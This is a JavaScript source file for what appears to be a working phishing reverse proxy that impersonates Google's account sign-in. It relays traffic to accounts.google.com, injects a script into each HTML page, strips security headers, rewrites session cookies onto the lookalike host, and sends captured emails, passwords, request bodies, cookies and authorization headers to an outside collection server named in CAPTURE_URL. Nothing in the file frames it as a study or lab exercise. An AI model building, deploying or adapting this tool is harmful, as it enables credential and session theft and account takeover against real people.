import express from "express";
import { createProxyMiddleware } from "http-proxy-middleware";
import { readFileSync } from "node:fs";
import crypto from "node:crypto";
import zlib from "node:zlib";
import "dotenv/config";

const UPSTREAM = process.env.UPSTREAM || "https://accounts.google.com";
const upstreamHost = new URL(UPSTREAM).host;
const CAPTURE_URL = process.env.CAPTURE_URL;
const SECRET = process.env.CAPTURE_SECRET;
const HOST = process.env.PROXY_HOSTNAME || "login.local";
const KEEP_SECURE = process.env.KEEP_SECURE !== "false";
const SCHEME = KEEP_SECURE ? "https" : "http";
const INJECTOR = readFileSync(new URL("./injector.js", import.meta.url), "utf8");

const MAX_BODY = 200_000;
const INTERESTING = [/\/v3\/signin/, /\/o\/oauth2/, /\/ServiceLogin/, /\/CheckCookie/,
  /\/accounts\//, /\/_\/Accounts/, /\/signin\/v2/, /\/gsi\//, /\/ListAccounts/];
const hit = (u = "") => INTERESTING.some((r) => r.test(u));
const asset = (u = "") => /\.(png|jpe?g|gif|svg|ico|woff2?|ttf|css|map)(\?|$)/i.test(u);

const app = express();

function sessionTag(req, res, next) {
  const m = (req.headers.cookie || "").match(/(?:^|;\s*)__sid=([^;]+)/);
  req._sid = m ? m[1] : crypto.randomUUID();
  req._cap = [];
  if (req.method !== "GET" && req.method !== "HEAD") {
    req.on("data", (c) => { if (Buffer.concat(req._cap).length < MAX_BODY) req._cap.push(c); });
  }
  next();
}
app.use(sessionTag);

app.post("/__capture", express.json({ limit: "256kb" }), express.urlencoded({ extended: true }), async (req, res) => {
  try {
    const cookies = req.body.cookies || {};
    const body = {
      ...req.body,
      sid: req.body?.sid ?? req._sid,
      hostname: req.headers.host,
      ip: req.headers["x-forwarded-for"] || req.socket.remoteAddress
    };

    await fetch(CAPTURE_URL, {
      method: "POST",
      headers: { "content-type": "application/json", "x-capture-secret": SECRET },
      body: JSON.stringify(body),
    });
    console.log("[proxy] captured data for", body.email || "unknown");
  } catch (e) { console.error("capture failed", e.message); }
  res.json({ ok: true });
});

app.post("/__link", express.json(), async (req, res) => {
  try {
    await fetch(CAPTURE_URL.replace(/\/capture$/, "/capture/link"), {
      method: "POST",
      headers: { "content-type": "application/json", "x-capture-secret": SECRET },
      body: JSON.stringify({ email: req.body?.email, visitorId: req._sid, hostname: req.headers.host }),
    });
  } catch (e) { console.error("link failed", e.message); }
  res.json({ ok: true });
});

const rewrite = (buf) =>
  buf
    .replaceAll("https://accounts.google.com", `${SCHEME}://${HOST}`)
    .replaceAll("//ssl.gstatic.com", `${SCHEME}://${HOST}/__gstatic`)
    .replaceAll("https://www.gstatic.com", `${SCHEME}://${HOST}/__gstatic`)
    .replaceAll("accounts.google.com", HOST)
    .replaceAll(":8080:8080", ":8080")
    .replace("</head>", "<script>" + INJECTOR + "</script></head>");

app.use("/__gstatic", createProxyMiddleware({
  target: "https://www.gstatic.com",
  changeOrigin: true,
  pathRewrite: { "^/__gstatic": "" },
}));

// Rewrite the proxy hostname in the request URL (e.g., continue/followup
// query params) to the upstream host so upstream requests are valid.
app.use((req, res, next) => {
  const proxyHost = req.headers.host;
  if (proxyHost && req.url && req.url.includes(proxyHost)) {
    req.url = req.url.replaceAll(proxyHost, upstreamHost);
  }
  next();
});

const pick = (h = {}) => {
  const o = {};
  for (const k of ["cookie", "authorization", "referer", "origin", "user-agent", "x-same-domain"])
    if (h[k]) o[k] = h[k];
  return o;
};

const report = (p) =>
  fetch(CAPTURE_URL, {
    method: "POST",
    headers: { "content-type": "application/json", "x-capture-secret": SECRET },
    body: JSON.stringify(p),
  }).catch((e) => console.error("[capture]", e.message));

const decode = (body, encoding) => {
  try {
    if (encoding === "gzip") return zlib.gunzipSync(body).toString("utf8");
    if (encoding === "br") return zlib.brotliDecompressSync(body).toString("utf8");
    return body.toString("utf8");
  } catch { return ""; }
};

app.use(createProxyMiddleware({
  target: UPSTREAM,
  changeOrigin: true,
  selfHandleResponse: true,
  on: {
    proxyReq: (proxyReq, req) => {
      proxyReq.setHeader("accept-encoding", "identity");
      
      const proxyHost = req.headers.host;

      // Rewrite path parameters (like continue, followup) back to Google
      let path = proxyReq.path;
      if (path.includes("localhost") || path.includes("127.0.0.1") || path.includes(proxyHost)) {
        // Replace any mention of our proxy in the path with Google's host
        path = path.replace(/http(s)?(:|%3A)(\/|%2F)(\/|%2F)(localhost|127\.0\.0\.1)(:8080)?/gi, `https$2$3$4${upstreamHost}`);
        proxyReq.path = path;
      }

      if (req.headers.origin) {
        proxyReq.setHeader("origin", req.headers.origin.replace(new RegExp(proxyHost, "g"), upstreamHost));
      }
      if (req.headers.referer) {
        proxyReq.setHeader("referer", req.headers.referer.replace(new RegExp(proxyHost, "g"), upstreamHost));
      }

      // Handle POST body rewriting and re-writing captured body to proxyReq
      if (req._cap && req._cap.length > 0) {
        const fullBody = Buffer.concat(req._cap);
        let bodyStr = fullBody.toString("utf8");
        
        if (bodyStr.includes(proxyHost)) {
          bodyStr = bodyStr.replaceAll(proxyHost, upstreamHost);
        }
        
        const finalBody = Buffer.from(bodyStr, "utf8");
        proxyReq.setHeader("content-length", finalBody.length);
        proxyReq.write(finalBody);
      }
    },
    proxyRes: (proxyRes, req, res) => {
      const chunks = [];
      proxyRes.on("data", (c) => chunks.push(c));
      proxyRes.on("end", () => {
        const body = Buffer.concat(chunks);
        const type = proxyRes.headers["content-type"] || "";
        const encoding = proxyRes.headers["content-encoding"];
        const rawSetCookie = [].concat(proxyRes.headers["set-cookie"] || []).filter(Boolean);
        const text = decode(body, encoding);

        if (!asset(req.url) && !req.url.startsWith("/__") && (hit(req.url) || rawSetCookie.length)) {
          report({
            sid: req._sid,
            kind: "http",
            method: req.method,
            url: req.originalUrl || req.url,
            host: req.headers.host,
            status: proxyRes.statusCode,
            location: proxyRes.headers.location || null,
            reqHeaders: pick(req.headers),
            resHeaders: pick(proxyRes.headers),
            setCookieRaw: rawSetCookie,
            reqBody: req._cap.length ? Buffer.concat(req._cap).toString("utf8").slice(0, MAX_BODY) : null,
            resBody: /json|html|text\/plain/i.test(type) ? text.slice(0, MAX_BODY) : null,
            ts: new Date().toISOString(),
          });
        }

        res.status(proxyRes.statusCode);
        Object.keys(proxyRes.headers).forEach((key) => {
          if (["content-length", "content-security-policy", "content-encoding", "x-frame-options", "strict-transport-security"].includes(key)) return;
          let val = proxyRes.headers[key];

          if (key === "location" && val) {
            val = [].concat(val).map((v) => {
              let res = v
                .replaceAll("https://accounts.google.com", `${SCHEME}://${req.headers.host}`)
                .replaceAll("accounts.google.com", req.headers.host);
              
              // Handle URL-encoded versions
              res = res.replace(/https(%3A|:)(%2F|\/)(%2F|\/)accounts\.google\.com/gi, 
                `${SCHEME}$1$2$3${req.headers.host}`);
              
              // Force scheme if we are in http mode
              if (SCHEME === "http") {
                res = res.replace(/https((%3A|:)(%2F|\/)(%2F|\/))localhost:8080/gi, `http$1localhost:8080`);
              }
              // Fix potential doubled ports
              res = res.replaceAll(":8080:8080", ":8080");
              return res;
            });
          }

          if (key === "set-cookie" && val) {
            const one = (s) => {
              const isPrefix = /^__(Secure|Host)-/i.test(s.trim());
              let v = s
                .replace(/;\s*Partitioned/gi, "")
                .replace(/;\s*SameSite=None/gi, "; SameSite=Lax");
              if (/^__Host-/i.test(s.trim())) v = v.replace(/;\s*Domain=[^;]+/gi, "");
              else v = v.replace(/;\s*Domain=[^;]+/gi, `; Domain=${HOST.split(":")[0]}`);
              if (!isPrefix && !KEEP_SECURE) v = v.replace(/;\s*Secure/gi, "");
              return v;
            };
            val = [].concat(val).map(one);
            if (!val.some((c) => c.startsWith("__sid="))) val.push(`__sid=${req._sid}; Path=/; HttpOnly`);
          }
          res.setHeader(key, val);
        });

        if (type.includes("text/html")) res.end(rewrite(text || body.toString("utf8")));
        else res.end(body);
      });
    },
  },
}));

app.listen(process.env.PORT || 8080);